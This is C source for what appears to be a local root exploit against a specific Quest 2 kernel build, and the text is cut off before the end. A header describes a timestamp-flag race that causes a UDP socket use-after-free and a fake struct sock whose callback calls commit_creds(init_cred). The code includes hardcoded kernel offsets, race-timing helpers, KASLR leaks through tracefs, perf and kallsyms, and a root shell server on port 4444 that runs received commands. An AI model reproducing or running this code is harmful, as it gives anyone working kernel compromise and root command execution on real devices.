/*
 * mochi_q2.c -- Rootbeer-Mochi: temp root for Quest 2 build 52371960023100150
 *               kernel 4.19.325-cip132-st16-g78e749c3966f
 *               (52371960021400150 is the same kernel image)
 *
 * CVE-2026-98276: non-atomic __set_bit RMW in the timestamp-enable path
 * races udp_lib_get_port()'s SOCK_RCU_FREE store.  The lost bit makes
 * close() free the UDP sock immediately instead of through call_rcu(),
 * while loopback RX still holds the raw pointer.
 *
 * The RX thread is parked inside the socket's cBPF filter (a long DIV
 * chain).  While it is parked the closer closes the victim and reclaims
 * the freed order-3 slab page with an AF_UNIX control buffer that carries
 * a fake struct sock:
 *
 *   sk_data_ready = __tasklet_schedule
 *   tasklet state = SCHED, count = 0
 *   tasklet func  = commit_creds, data = init_cred
 *
 * The enqueue path calls sk_data_ready(sk) from the same NET_RX softirq,
 * so the TASKLET runs inline at the end of our sendto() with
 * current == exploit thread, and commit_creds(init_cred) makes us root.
 *
 * Target rx-flow facts (verified against vmlinux.elf):
 *   - sk_filter_trim_cap calls security_sock_rcv_skb() before loading
 *     sk->sk_filter; with sk_family == 0 the SELinux hook reads
 *     sk_security->sid and returns 0 without an AVC check.
 *   - __udp_enqueue_schedule_skb writes the skb through sk_receive_queue
 *     at 0xc8/0xd0 (scratch = uevent_helper), qlen at 0xd8, slock 0xdc,
 *     rmem 0xe0, forward_alloc 0xf8, rcvbuf 0x104, flags 0x60 and then
 *     calls [sk+0x2a0](sk).
 *
 * Usage:
 *   mochi_q2 [-k <runtime _text>] [-b build] [-l log]
 *                     [-a attempts] [-n groom_n] [-f filt_insns]
 *                     [-c "cmd"] [-N]
 *
 * KASLR: run under adb shell (shell domain) so the tracefs leak works,
 * or pass -k with the runtime _text.  untrusted_app cannot read tracefs,
 * perf callchains or kallsyms, so the app path needs an external -k.
 *
 * On success this process must stay alive; it owns the root shell server.
 */

#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <stdarg.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <limits.h>
#include <sched.h>
#include <signal.h>
#include <pthread.h>
#include <semaphore.h>
#include <time.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <sys/resource.h>
#include <sys/system_properties.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <net/if.h>
#include <linux/sockios.h>
#include <linux/filter.h>
#include <linux/futex.h>
#include <linux/perf_event.h>

#ifndef SIOCGSTAMPNS
#define SIOCGSTAMPNS 0x8907
#endif
#ifndef SO_TIMESTAMPNS
#define SO_TIMESTAMPNS 35
#endif
#ifndef __NR_fsetxattr
#define __NR_fsetxattr 7
#endif

/* Rootbeer-Mochi ships the temp-root payload only.  The persistent devinfo
 * writer stays in the source but is compiled out unless Q2_ENABLE_DEVINFO
 * is defined; the app build uses that for the perma-root chain.
 */
#ifdef Q2_ENABLE_DEVINFO
#define MOCHI_DEVINFO 1
#endif

/* ------------------------------------------------------------------ */
/* target: builds 52371960023100150 / 52371960021400150                */
/* One kernel image: both vmlinux.elf files differ only in the build   */
/* date string and the GNU build-id.  Every offset below matches.      */
/* ------------------------------------------------------------------ */

#define TARGET_BUILD   "52371960023100150"
#define TARGET_BUILD_2 "52371960021400150"

#define TEXT_LINK          0xffffff8008080000ULL
#define OFF_COMMIT_CREDS   0x6b4d4ULL
#define OFF_INIT_CRED      0x1b5a460ULL
#define OFF_UDP_PROT       0x1c976d0ULL
#define OFF_TASKLET_SCHED  0x453d0ULL
#define OFF_TRACE_WCHAN    0x63ac8ULL
#define OFF_UEVENT_HELPER  0x1dcb530ULL

#define SK_FLAGS        0x60
#define SK_PROT         0x28
#define SK_RXQ          0xc8
#define SK_SLOCK        0xdc
#define SK_RMEM         0xe0
#define SK_FWD          0xf8
#define SK_RCVBUF       0x104
#define SK_FILTER       0x108
#define SK_SECURITY     0x280
#define SK_DR           0x2a0
#define INET_CMSG_FLAGS 0x32e

#define SLOT_SIZE 0x480
#define PAGE_LEN  32768

#define GROOM_MAX 4096
#define CTL_DRAIN 10
#define BURST_MAX 32

/* One closer per core.  Four spinners on two little cores timeslice each
 * other, and a closer that is off-CPU when the go flag flips loses tens of
 * microseconds - fatal for a window this narrow.
 */
#define NCLOSER 2
#define CLOSER_CPU0 2
#define BINDER_CPU 1
#define MAIN_CPU 0

#define ROOT_SHELL_PORT 4444

/* ------------------------------------------------------------------ */
/* logging                                                             */
/* ------------------------------------------------------------------ */

static int g_logfd = -1;
static int g_kmsgfd = -1;
static int g_quiet;

static void logmsg(const char *fmt, ...)
{
	char b[768];
	va_list ap;
	int n;

	va_start(ap, fmt);
	n = vsnprintf(b, sizeof(b), fmt, ap);
	va_end(ap);
	if (n <= 0)
		return;
	if (!g_quiet) {
		ssize_t r = write(1, b, (size_t)n);
		(void)r;
	}
	if (g_logfd >= 0) {
		ssize_t r = write(g_logfd, b, (size_t)n);
		(void)r;
	}
	if (g_kmsgfd >= 0) {
		char kb[832];

		n = snprintf(kb, sizeof(kb), "<6>q2root[%d]: %.*s",
			     getpid(), n, b);
		if (n > 0) {
			ssize_t r = write(g_kmsgfd, kb, (size_t)n);
			(void)r;
		}
	}
}
#define LOG(...) logmsg(__VA_ARGS__)

static void open_log(const char *path)
{
	g_logfd = open(path, O_WRONLY | O_CREAT | O_APPEND | O_SYNC, 0644);
	if (g_logfd < 0)
		g_logfd = open(path, O_WRONLY | O_CREAT | O_TRUNC | O_SYNC,
			       0644);
	g_kmsgfd = open("/dev/kmsg", O_WRONLY);
}

/* ------------------------------------------------------------------ */
/* runtime                                                             */
/* ------------------------------------------------------------------ */

static uint64_t g_kbase;
static int g_attempts = 20000;
static int g_groom_n = 512;
static int g_filt = 4095;
/* SIOCGSTAMPNS is the only lock-free way to touch the timestamp flag.
 * SO_TIMESTAMPNS goes through sock_setsockopt -> lock_sock, and
 * inet_bind -> __inet_bind holds that same lock across get_port, so the
 * setsockopt always serializes after the bind and can never race it.
 * -t 1 / -t 2 are accepted for old scripts and clamped to 0. */
static int g_ts_mode;
static int g_noshell;
static const char *g_run_cmd;
#ifdef MOCHI_DEVINFO
static int g_devinfo;
#endif

static uint64_t g_close_base_ns;
static uint64_t g_close_step_ns = 50;
static uint64_t g_close_period = 2400;	/* 0..120us, 50ns granularity */
static uint64_t g_bind_base_ns;
static uint64_t g_bind_step_ns = 2;
static uint64_t g_bind_period = 4096;
static uint64_t g_bind_delay_ns;
/* The bind-vs-ioctl race is one lost-update window inside
 * sock_enable_timestamp().  The bind's flag store sits at the end of a
 * multi-microsecond syscall, so the old fixed 0..8us sweep can aim
 * nowhere near it.  The window is measured standalone before the loop
 * (16 fresh sockets, min), never from the contended attempt 0: that
 * measurement came back 32us against a 7us steady state and aimed the
 * sweep at the wrong half of the cycle. */
static int g_bind_auto = 1;
static uint64_t g_bind_cal_ns;
static uint64_t g_ts_cal_ns;
/* Live minima/maxima from the first attempts.  The standalone calibration
 * runs on a fresh socket with an empty receive queue, so its ioctl cost is
 * the short error path (1.9us seen on hardware against 8.5-10.4us in the
 * race) and its bind cost is the uncontended one (6.8us against 24-40us). */
static uint64_t g_bt_min = UINT64_MAX, g_bt_max, g_tt_min = UINT64_MAX;
/* 32 datagrams cover the sweep.  With a burst of 8 the RX train ended
 * around 35us while the closer kept sweeping to 120us, so two thirds of
 * every period could not win: the close landed after the last packet and
 * the attempt was pure cost.  The default train now matches the sweep,
 * and the sweep is re-sized from the measured train at attempt 0. */
static int g_burst = 32;
static int g_close_auto = 1;
static uint64_t g_burst_ns;
static uint64_t g_loop_t0_ms;
static int g_probe_only;
/* Pressure threads per racer CPU. A 2-instruction read-modify-write can only
 * lose an update when the thread is preempted between its load and its store,
 * so the racers are deliberately oversubscribed: spinners on the ioctl and
 * bind CPUs force the scheduler to rotate them, turning a ~2ns window into a
 * scheduling-quantum one. */
static int g_spread;
static volatile int g_press_stop;

static int g_xfd = -1;
static unsigned char *g_page;
static unsigned char g_tpl[SLOT_SIZE];
static size_t g_ctl_len = 20479;

static void pin_cpu(int cpu)
{
	cpu_set_t set;

	CPU_ZERO(&set);
	CPU_SET(cpu, &set);
	if (sched_setaffinity(0, sizeof(set), &set) != 0) {
		CPU_ZERO(&set);
		CPU_SET(0, &set);
		sched_setaffinity(0, sizeof(set), &set);
	}
}

static void unpin_cpu(void)
{
	cpu_set_t set;
	long n = sysconf(_SC_NPROCESSORS_ONLN);
	int i;

	CPU_ZERO(&set);
	if (n <= 0)
		n = 1;
	for (i = 0; i < n && i < 32; i++)
		CPU_SET(i, &set);
	sched_setaffinity(0, sizeof(set), &set);
}

/* Runs on a racer's CPU and yields often, so the CFS runqueue rotates the
 * racer instead of letting it finish its read-modify-write uninterrupted. */
static void *pressure_worker(void *arg)
{
	int cpu = (int)(intptr_t)arg;

	pin_cpu(cpu);
	while (!g_press_stop) {
		int k;

		for (k = 0; k < 48; k++)
			__asm__ volatile("nop" ::: "memory");
		sched_yield();
	}
	return NULL;
}

static inline uint64_t rd_cntfrq(void)
{
	uint64_t v;

	__asm__ volatile("mrs %0, cntfrq_el0" : "=r"(v));
	return v;
}

static inline uint64_t rd_cnt(void)
{
	uint64_t v;

	__asm__ volatile("isb; mrs %0, cntvct_el0" : "=r"(v));
	return v;
}

static uint64_t g_freq;

static uint64_t ns_ticks(uint64_t ns)
{
	return (ns * g_freq) / 1000000000ULL;
}

static uint64_t ticks_ns(uint64_t t)
{
	return (t * 1000000000ULL) / g_freq;
}

static void spin_ns(uint64_t ns)
{
	uint64_t t0, t;

	if (!ns)
		return;
	t0 = rd_cnt();
	t = ns_ticks(ns);
	while (rd_cnt() - t0 < t)
		__asm__ volatile("nop" ::: "memory");
}

static uint64_t mono_ms(void)
{
	struct timespec ts;

	clock_gettime(CLOCK_MONOTONIC, &ts);
	return (uint64_t)ts.tv_sec * 1000ULL + (uint64_t)ts.tv_nsec / 1000000ULL;
}

/* ------------------------------------------------------------------ */
/* KASLR leak                                                          */
/* ------------------------------------------------------------------ */

#define TRACEFS          "/sys/kernel/tracing"
#define TRACE_FORMAT     TRACEFS "/events/sched/sched_blocked_reason/format"
#define TRACE_ENABLE     TRACEFS "/events/sched/sched_blocked_reason/enable"
#define TRACE_ON         TRACEFS "/tracing_on"
#define TRACE_CLEAR      TRACEFS "/trace"
#define TRACE_PERCPU_RAW TRACEFS "/per_cpu/cpu%d/trace_pipe_raw"

#define TR_MAX_WORKERS     32
#define TR_WORKERS_DEFAULT 32
#define TR_HOLD_MS_DEFAULT 1000
#define TR_TIMEOUT_MS      50
#define TR_MAX_SAMPLES     65536
#define TR_MAX_TIDS        64

static int tr_event_id = -1;
static int tr_caller_off = -1;
static int tr_io_wait_off = -1;
static int tr_pid_off = -1;
static volatile int tr_stop;
static volatile int tr_start;
static volatile int tr_ready;
static int tr_worker_tids[TR_MAX_TIDS];
static int tr_our_tids[TR_MAX_TIDS];
static int tr_our_tid_count;
static int tr_use_pid_filter;
static int tr_use_io_filter;
static int tr_futex_words[TR_MAX_WORKERS];
static unsigned long tr_dbg_raw, tr_dbg_pid_pass, tr_dbg_io_pass;
static unsigned long tr_dbg_align_pass, tr_dbg_align_drop, tr_dbg_io_one;
static uint32_t tr_dbg_first_pids[16];
static unsigned long tr_dbg_first_pid_count;

static char *tr_read_file(const char *path)
{
	int fd = open(path, O_RDONLY);
	char *b;
	size_t cap = 8192, used = 0;

	if (fd < 0)
		return NULL;
	b = malloc(cap);
	if (!b) {
		close(fd);
		return NULL;
	}
	while (used + 1 < cap) {
		ssize_t n = read(fd, b + used, cap - used - 1);

		if (n < 0) {
			free(b);
			close(fd);
			return NULL;
		}
		if (n == 0)
			break;
		used += (size_t)n;
		if (used > 1024 * 1024)
			break;
	}
	close(fd);
	b[used] = 0;
	return b;
}

static int tr_write_file(const char *path, const char *val)
{
	int fd = open(path, O_WRONLY);
	ssize_t n;

	if (fd < 0)
		return -1;
	n = write(fd, val, strlen(val));
	close(fd);
	return n == (ssize_t)strlen(val) ? 0 : -1;
}

static int tr_parse_format(void)
{
	char *f = tr_read_file(TRACE_FORMAT);
	char *p, *q;

	if (!f)
		return -1;
	p = strstr(f, "ID:");
	if (p)
		tr_event_id = atoi(p + 3);
	p = strstr(f, "caller");
	if (p) {
		q = strstr(p, "offset:");
		if (q)
			tr_caller_off = atoi(q + 7);
	}
	p = strstr(f, "pid_t pid");
	if (!p)
		p = strstr(f, " pid;");
	if (p) {
		q = strstr(p, "offset:");
		if (q)
			tr_pid_off = atoi(q + 7);
	}
	p = strstr(f, "io_wait");
	if (p) {
		q = strstr(p, "offset:");
		if (q)
			tr_io_wait_off = atoi(q + 7);
	}
	free(f);
	return (tr_event_id < 0 || tr_caller_off < 0) ? -1 : 0;
}

static int tr_tid_mine(uint32_t pid)
{
	int i;

	if (tr_our_tid_count == 0)
		return 1;
	for (i = 0; i < tr_our_tid_count; i++)
		if ((uint32_t)tr_our_tids[i] == pid)
			return 1;
	return 0;
}

static void tr_collect_tids(int nworkers)
{
	int i;

	tr_our_tid_count = 0;
	for (i = 0; i < nworkers && tr_our_tid_count < TR_MAX_TIDS; i++)
		if (tr_worker_tids[i] > 0)
			tr_our_tids[tr_our_tid_count++] = tr_worker_tids[i];
	if (tr_our_tid_count < TR_MAX_TIDS) {
		int self = (int)syscall(SYS_gettid);
		int dup = 0;

		for (i = 0; i < tr_our_tid_count; i++)
			if (tr_our_tids[i] == self) {
				dup = 1;
				break;
			}
		if (!dup)
			tr_our_tids[tr_our_tid_count++] = self;
	}
}

static void *tr_worker_fn(void *arg)
{
	int idx = (int)(intptr_t)arg;
	int *fw;

	if (idx >= 0 && idx < TR_MAX_TIDS)
		tr_worker_tids[idx] = (int)syscall(SYS_gettid);
	__sync_fetch_and_add(&tr_ready, 1);
	while (!tr_start)
		usleep(50);
	fw = &tr_futex_words[idx & (TR_MAX_WORKERS - 1)];
	while (!tr_stop) {
		struct timespec ts;

		ts.tv_sec = TR_TIMEOUT_MS / 1000;
		ts.tv_nsec = (TR_TIMEOUT_MS % 1000) * 1000000L;
		syscall(SYS_futex, fw, FUTEX_WAIT_PRIVATE, 0, &ts, NULL, 0);
	}
	return NULL;
}

static void tr_parse_page(const uint8_t *pg, size_t len, uint64_t *v,
			  int *n, int max)
{
	size_t p;

	if (len < 16)
		return;
	p = 16;
	while (p + 4 <= len) {
		uint32_t hdr;
		unsigned tlen;
		size_t evlen;

		memcpy(&hdr, pg + p, 4);
		tlen = hdr & 0x1f;
		if (tlen == 0)
			break;
		else if (tlen == 1 || tlen == 2)
			evlen = 4;
		else if (tlen <= 28)
			evlen = 4 + tlen * 4;
		else if (tlen == 29)
			evlen = 8;
		else if (tlen == 30)
			evlen = 12;
		else
			evlen = 16;
		if (p + evlen > len)
			break;
		if (tlen >= 3 && tlen <= 28) {
			const uint8_t *pl = pg + p + 4;
			size_t plen = tlen * 4;

			if (plen >= 2) {
				uint16_t et;

				memcpy(&et, pl, 2);
				if (et == tr_event_id &&
				    (size_t)tr_caller_off + 8 <= plen) {
					uint32_t event_pid = 0;
					uint8_t event_io = 0;
					uint64_t caller = 0;
					int keep = 1;

					if (tr_pid_off >= 0 &&
					    (size_t)tr_pid_off + 4 <= plen)
						memcpy(&event_pid,
						       pl + tr_pid_off, 4);
					if (tr_io_wait_off >= 0 &&
					    (size_t)tr_io_wait_off < plen)
						event_io =
							pl[tr_io_wait_off];
					memcpy(&caller, pl + tr_caller_off, 8);

					tr_dbg_raw++;
					if (tr_dbg_first_pid_count < 16)
						tr_dbg_first_pids
							[tr_dbg_first_pid_count++] =
							event_pid;
					if (event_io == 1)
						tr_dbg_io_one++;
					if (tr_use_pid_filter &&
					    tr_our_tid_count > 0 &&
					    tr_pid_off >= 0 &&
					    !tr_tid_mine(event_pid))
						keep = 0;
					if (keep)
						tr_dbg_pid_pass++;
					if (keep && tr_use_io_filter &&
					    tr_io_wait_off >= 0 &&
					    event_io != 0)
						keep = 0;
					if (keep && caller && OFF_TRACE_WCHAN != 0) {
						if (caller < TEXT_LINK +
						    OFF_TRACE_WCHAN) {
							tr_dbg_align_drop++;
							keep = 0;
						} else if ((caller -
							    TEXT_LINK -
							    OFF_TRACE_WCHAN) &
							   0x1fffffULL) {
							tr_dbg_align_drop++;
							keep = 0;
						}
					}
					if (keep) {
						tr_dbg_io_pass++;
						if (caller) {
							tr_dbg_align_pass++;
							if (*n < max)
								v[(*n)++] =
									caller;
						}
					}
				}
			}
		}
		p += evlen;
	}
}

static void tr_capture_cpu(int cpu, uint64_t *v, int *n, int max)
{
	char path[256];
	int fd;
	size_t bs = 4096 * 4;
	uint8_t *buf;
	ssize_t r;

	snprintf(path, sizeof(path), TRACE_PERCPU_RAW, cpu);
	fd = open(path, O_RDONLY | O_NONBLOCK);
	if (fd < 0)
		return;
	buf = malloc(bs);
	if (!buf) {
		close(fd);
		return;
	}
	while ((r = read(fd, buf, bs)) > 0) {
		ssize_t o;

		for (o = 0; o < r; o += 4096) {
			size_t c = (size_t)r - (size_t)o;

			if (c > 4096)
				c = 4096;
			tr_parse_page(buf + o, c, v, n, max);
		}
	}
	free(buf);
	close(fd);
}

static int tr_cmp_u64(const void *a, const void *b)
{
	uint64_t x = *(const uint64_t *)a, y = *(const uint64_t *)b;

	return (x > y) - (x < y);
}

static int tr_env_int(const char *name, int fallback)
{
	const char *v = getenv(name);
	char *end = NULL;
	long parsed;

	if (!v || !*v)
		return fallback;
	errno = 0;
	parsed = strtol(v, &end, 0);
	if (errno || !end || *end || parsed <= 0 || parsed > (1 << 20))
		return fallback;
	return (int)parsed;
}

static uint64_t kaslr_leak_tracefs(void)
{
	pthread_t th[TR_MAX_WORKERS];
	int workers, hold_ms, ns = 0, i, c;
	long ncpu;
	static uint64_t samples[TR_MAX_SAMPLES];
	uint64_t best = 0, cand;
	int bestc = 0;

	if (access(TRACE_FORMAT, R_OK) != 0) {
		LOG("[-] tracefs not readable errno=%d (%s)\n", errno,
		    strerror(errno));
		return 0;
	}
	if (tr_parse_format() < 0) {
		LOG("[-] tracefs format parse failed\n");
		return 0;
	}
	LOG("[*] tracefs id=%d caller_off=%d pid_off=%d io_off=%d\n",
	    tr_event_id, tr_caller_off, tr_pid_off, tr_io_wait_off);

	tr_use_pid_filter = getenv("KUGEL_TR_PIDFILTER") &&
			    !strcmp(getenv("KUGEL_TR_PIDFILTER"), "1");
	tr_use_io_filter = getenv("KUGEL_TR_IOFILTER") &&
			   !strcmp(getenv("KUGEL_TR_IOFILTER"), "1");
	tr_dbg_raw = tr_dbg_pid_pass = tr_dbg_io_pass = 0;
	tr_dbg_align_pass = tr_dbg_align_drop = tr_dbg_io_one = 0;
	tr_dbg_first_pid_count = 0;
	workers = tr_env_int("KUGEL_TR_WORKERS", TR_WORKERS_DEFAULT);
	hold_ms = tr_env_int("KUGEL_TR_HOLD_MS", TR_HOLD_MS_DEFAULT);
	if (workers < 2)
		workers = 2;
	if (workers > TR_MAX_WORKERS)
		workers = TR_MAX_WORKERS;

	tr_ready = tr_start = tr_stop = 0;
	memset(tr_worker_tids, 0, sizeof(tr_worker_tids));
	memset(tr_futex_words, 0, sizeof(tr_futex_words));
	tr_our_tid_count = 0;
	for (i = 0; i < workers; i++)
		pthread_create(&th[i], NULL, tr_worker_fn, (void *)(intptr_t)i);
	while (tr_ready < workers)
		usleep(100);
	tr_collect_tids(workers);

	tr_write_file(TRACE_ON, "0");
	tr_write_file(TRACE_CLEAR, "0");
	tr_write_file(TRACE_ENABLE, "0");
	if (tr_write_file(TRACE_ENABLE, "1") < 0) {
		LOG("[-] tracefs enable failed errno=%d\n", errno);
		tr_stop = 1;
		for (i = 0; i < workers; i++)
			pthread_join(th[i], NULL);
		return 0;
	}
	if (tr_write_file(TRACE_ON, "1") < 0) {
		LOG("[-] tracing_on failed errno=%d\n", errno);
		tr_write_file(TRACE_ENABLE, "0");
		tr_stop = 1;
		for (i = 0; i < workers; i++)
			pthread_join(th[i], NULL);
		return 0;
	}
	tr_start = 1;
	usleep((useconds_t)hold_ms * 1000);
	tr_write_file(TRACE_ON, "0");
	tr_stop = 1;
	for (i = 0; i < workers; i++)
		pthread_join(th[i], NULL);
	tr_write_file(TRACE_ENABLE, "0");

	ncpu = sysconf(_SC_NPROCESSORS_ONLN);
	if (ncpu <= 0)
		ncpu = 1;
	if (ncpu > 64)
		ncpu = 64;
	for (c = 0; c < (int)ncpu; c++)
		tr_capture_cpu(c, samples, &ns, TR_MAX_SAMPLES);

	LOG("[*] tracefs raw=%lu pid_pass=%lu io_pass=%lu align=%lu drop=%lu\n",
	    tr_dbg_raw, tr_dbg_pid_pass, tr_dbg_io_pass,
	    tr_dbg_align_pass, tr_dbg_align_drop);
	if (ns < 8) {
		LOG("[-] tracefs %d samples (raw=%lu drop=%lu)\n", ns,
		    tr_dbg_raw, tr_dbg_align_drop);
		return 0;
	}
	qsort(samples, (size_t)ns, sizeof(uint64_t), tr_cmp_u64);
	for (i = 0; i < ns;) {
		int j = i;

		while (j < ns && samples[j] == samples[i])
			j++;
		if (j - i > bestc) {
			bestc = j - i;
			best = samples[i];
		}
		i = j;
	}
	LOG("[*] tracefs mode=%016llx votes=%d/%d\n",
	    (unsigned long long)best, bestc, ns);
	if (bestc < 8) {
		LOG("[-] tracefs mode too weak\n");
		return 0;
	}
	cand = best - OFF_TRACE_WCHAN;
	if (cand == 0 ||
	    (cand & 0x1fffffULL) != (TEXT_LINK & 0x1fffffULL)) {
		LOG("[-] tracefs cand=%016llx not granule aligned\n",
		    (unsigned long long)cand);
		return 0;
	}
	LOG("[+] tracefs base=%016llx slide=%016llx\n",
	    (unsigned long long)cand,
	    (unsigned long long)(cand - TEXT_LINK));
	return cand;
}

static uint64_t kaslr_leak_perf(void)
{
	struct perf_event_attr pe;
	int pfd;
	size_t bufsz;
	void *ring;
	struct perf_event_mmap_page *mp;
	uint8_t *data;
	uint64_t head, pos = 0;
	uint64_t buckets[128] = {0};
	int counts[128] = {0};
	int nb = 0, ns = 0;
	static uint64_t samples[20000];
	uint64_t best = 0, lo, hi, minc = ~0ULL, cand, hits = 0;
	int bestc = 0, i;

	memset(&pe, 0, sizeof(pe));
	pe.type = PERF_TYPE_SOFTWARE;
	pe.config = PERF_COUNT_SW_TASK_CLOCK;
	pe.size = sizeof(pe);
	pe.sample_type = PERF_SAMPLE_CALLCHAIN;
	pe.sample_period = 1000000;
	pe.disabled = 1;
	pfd = (int)syscall(__NR_perf_event_open, &pe, 0, -1, -1, 0);
	if (pfd < 0) {
		LOG("[-] perf_event_open errno=%d (%s)\n", errno,
		    strerror(errno));
		return 0;
	}
	bufsz = (1 + 64) * 4096;
	ring = mmap(NULL, bufsz, PROT_READ | PROT_WRITE, MAP_SHARED, pfd, 0);
	if (ring == MAP_FAILED) {
		LOG("[-] perf mmap errno=%d\n", errno);
		close(pfd);
		return 0;
	}
	ioctl(pfd, PERF_EVENT_IOC_RESET, 0);
	ioctl(pfd, PERF_EVENT_IOC_ENABLE, 0);
	{
		char z = 0;
		int dn = open("/dev/null", O_WRONLY);

		if (dn >= 0) {
			for (i = 0; i < 400000; i++)
				write(dn, &z, 1);
			close(dn);
		}
	}
	ioctl(pfd, PERF_EVENT_IOC_DISABLE, 0);
	mp = ring;
	data = (uint8_t *)ring + 4096;
	head = mp->data_head;
	__sync_synchronize();
	while (pos < head && pos < bufsz - 4096) {
		struct perf_event_header *h =
			(struct perf_event_header *)(data + (pos % (64 * 4096)));

		if (!h->size)
			break;
		if (h->type == PERF_RECORD_SAMPLE) {
			uint64_t *p = (uint64_t *)(h + 1);
			uint64_t nr = *p++;
			uint64_t k;

			for (k = 0; k < nr && k < 32; k++) {
				uint64_t a = p[k];
				uint64_t b;
				int f = 0, j;

				if (a < 0xffffff8000000000ULL ||
				    a >= 0xffffffc000000000ULL)
					continue;
				if (ns < 20000)
					samples[ns++] = a;
				b = a & ~0x1fffffULL;
				for (j = 0; j < nb; j++)
					if (buckets[j] == b) {
						counts[j]++;
						f = 1;
						break;
					}
				if (!f && nb < 128) {
					buckets[nb] = b;
					counts[nb++] = 1;
				}
			}
		}
		pos += h->size;
	}
	munmap(ring, bufsz);
	close(pfd);
	if (!nb)
		return 0;
	for (i = 0; i < nb; i++)
		if (counts[i] > bestc) {
			bestc = counts[i];
			best = buckets[i];
		}
	lo = best > 0x1000000ULL ? best - 0x1000000ULL : 0;
	hi = best + 0x1000000ULL;
	for (i = 0; i < ns; i++)
		if (samples[i] >= lo && samples[i] < hi &&
		    samples[i] < minc)
			minc = samples[i];
	if (minc == ~0ULL)
		return 0;
	cand = (minc & ~0x1fffffULL) + 0x80000ULL;
	for (i = 0; i < ns; i++)
		if (samples[i] >= cand && samples[i] - cand < 0x1000000ULL)
			hits++;
	LOG("[*] perf samples=%d cand=0x%llx hits=%llu\n", ns,
	    (unsigned long long)cand, (unsigned long long)hits);
	if (hits >= 100 && hits * 2 >= (uint64_t)ns)
		return cand;
	return 0;
}

/* Some builds leave kptr_restrict at 0 (or grant CAP_SYSLOG to shell).
 * /proc/kallsyms is then the cheapest and most precise source: it is the
 * linker symbol table, so _text is exact, not inferred.
 */
static uint64_t kaslr_leak_kallsyms(void)
{
	FILE *f = fopen("/proc/kallsyms", "re");
	char line[256];
	uint64_t addr = 0;
	char type, name[128];

	if (!f) {
		LOG("[-] kallsyms open errno=%d (%s)\n", errno,
		    strerror(errno));
		return 0;
	}
	while (fgets(line, sizeof(line), f)) {
		if (sscanf(line, "%llx %c %127s",
			   (unsigned long long *)&addr, &type, name) != 3)
			continue;
		if (!strcmp(name, "_text")) {
			fclose(f);
			if (!addr) {
				LOG("[-] kallsyms addresses are zeroed "
				    "(kptr_restrict)\n");
				return 0;
			}
			LOG("[+] kallsyms _text=%016llx slide=%016llx\n",
			    (unsigned long long)addr,
			    (unsigned long long)(addr - TEXT_LINK));
			return addr;
		}
	}
	fclose(f);
	LOG("[-] kallsyms has no _text\n");
	return 0;
}

static uint64_t kaslr_leak_auto(void)
{
	const char *src = getenv("KUGEL_KASLR_SOURCE");
	uint64_t k;

	if (src && !strcmp(src, "kallsyms"))
		return kaslr_leak_kallsyms();
	if (!src || !*src) {
		k = kaslr_leak_kallsyms();
		if (k)
			return k;
	}

	if (src && !strcmp(src, "perf"))
		return kaslr_leak_perf();
	if (src && !strcmp(src, "tracefs"))
		return kaslr_leak_tracefs();
	if (src && !strcmp(src, "verify")) {
		uint64_t a = kaslr_leak_tracefs();
		uint64_t b = kaslr_leak_perf();

		LOG("[*] verify tf=%016llx perf=%016llx\n",
		    (unsigned long long)a, (unsigned long long)b);
		return a && b && a == b ? a : (a ? a : b);
	}
	{
		uint64_t k = kaslr_leak_tracefs();

		if (k)
			return k;
		LOG("[!] tracefs failed, trying perf\n");
		return kaslr_leak_perf();
	}
}

/* ------------------------------------------------------------------ */
/* root shell server                                                   */
/* ------------------------------------------------------------------ */

static void *root_shell_server(void *arg)
{
	int srv, one = 1;
	struct sockaddr_in addr;

	(void)arg;
	srv = socket(AF_INET, SOCK_STREAM, 0);
	if (srv < 0)
		return NULL;
	setsockopt(srv, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
	memset(&addr, 0, sizeof(addr));
	addr.sin_family = AF_INET;
	addr.sin_port = htons(ROOT_SHELL_PORT);
	addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
	if (bind(srv, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
		LOG("[sh] bind :%d errno=%d\n", ROOT_SHELL_PORT, errno);
		close(srv);
		return NULL;
	}
	listen(srv, 8);
	LOG("[sh] root shell on 127.0.0.1:%d\n", ROOT_SHELL_PORT);
	for (;;) {
		int cli = accept(srv, NULL, NULL);
		pid_t pid;

		if (cli < 0) {
			if (errno == EINTR)
				continue;
			usleep(100000);
			continue;
		}
		pid = fork();
		if (pid == 0) {
			int fd, devnull;
			FILE *in;
			char line[2048];

			setsid();
			unpin_cpu();
			fd = open("/proc/self/attr/exec", O_WRONLY);
			if (fd >= 0) {
				write(fd, "u:r:shell:s0", 12);
				close(fd);
			}
			dup2(cli, 0);
			dup2(cli, 1);
			devnull = open("/dev/null", O_WRONLY);
			if (devnull >= 0) {
				dup2(devnull, 2);
				close(devnull);
			}
			close(cli);
			close(srv);
			in = fdopen(0, "r");
			if (!in)
				_exit(1);
			while (fgets(line, sizeof(line), in)) {
				char *nl = strchr(line, '\n');
				FILE *cmd;
				char buf[4096];

				if (nl)
					*nl = 0;
				if (!line[0])
					continue;
				cmd = popen(line, "r");
				if (!cmd)
					continue;
				while (fgets(buf, sizeof(buf), cmd))
					write(1, buf, strlen(buf));
				pclose(cmd);
			}
			_exit(0);
		}
		close(cli);
		while (waitpid(-1, NULL, WNOHANG) > 0)
			;
	}
	return NULL;
}

static void spawn_root_shell(void)
{
	pthread_t t;
	pthread_attr_t a;

	pthread_attr_init(&a);
	pthread_attr_setdetachstate(&a, PTHREAD_CREATE_DETACHED);
	if (pthread_create(&t, &a, root_shell_server, NULL) != 0)
		LOG("[sh] pthread_create errno=%d\n", errno);
	pthread_attr_destroy(&a);
}

#ifdef MOCHI_DEVINFO
static const char *devinfo_tool(void)
{
	static char buf[PATH_MAX];
	char exe[PATH_MAX];
	ssize_t n;

	n = readlink("/proc/self/exe", exe, sizeof(exe) - 1);
	if (n > 0) {
		char *slash;

		exe[n] = 0;
		slash = strrchr(exe, '/');
		if (slash) {
			*slash = 0;
			snprintf(buf, sizeof(buf), "%s/libq2devinfo.so", exe);
			if (access(buf, X_OK) == 0)
				return buf;
		}
	}
	if (access("/data/local/tmp/q2devinfo", X_OK) == 0)
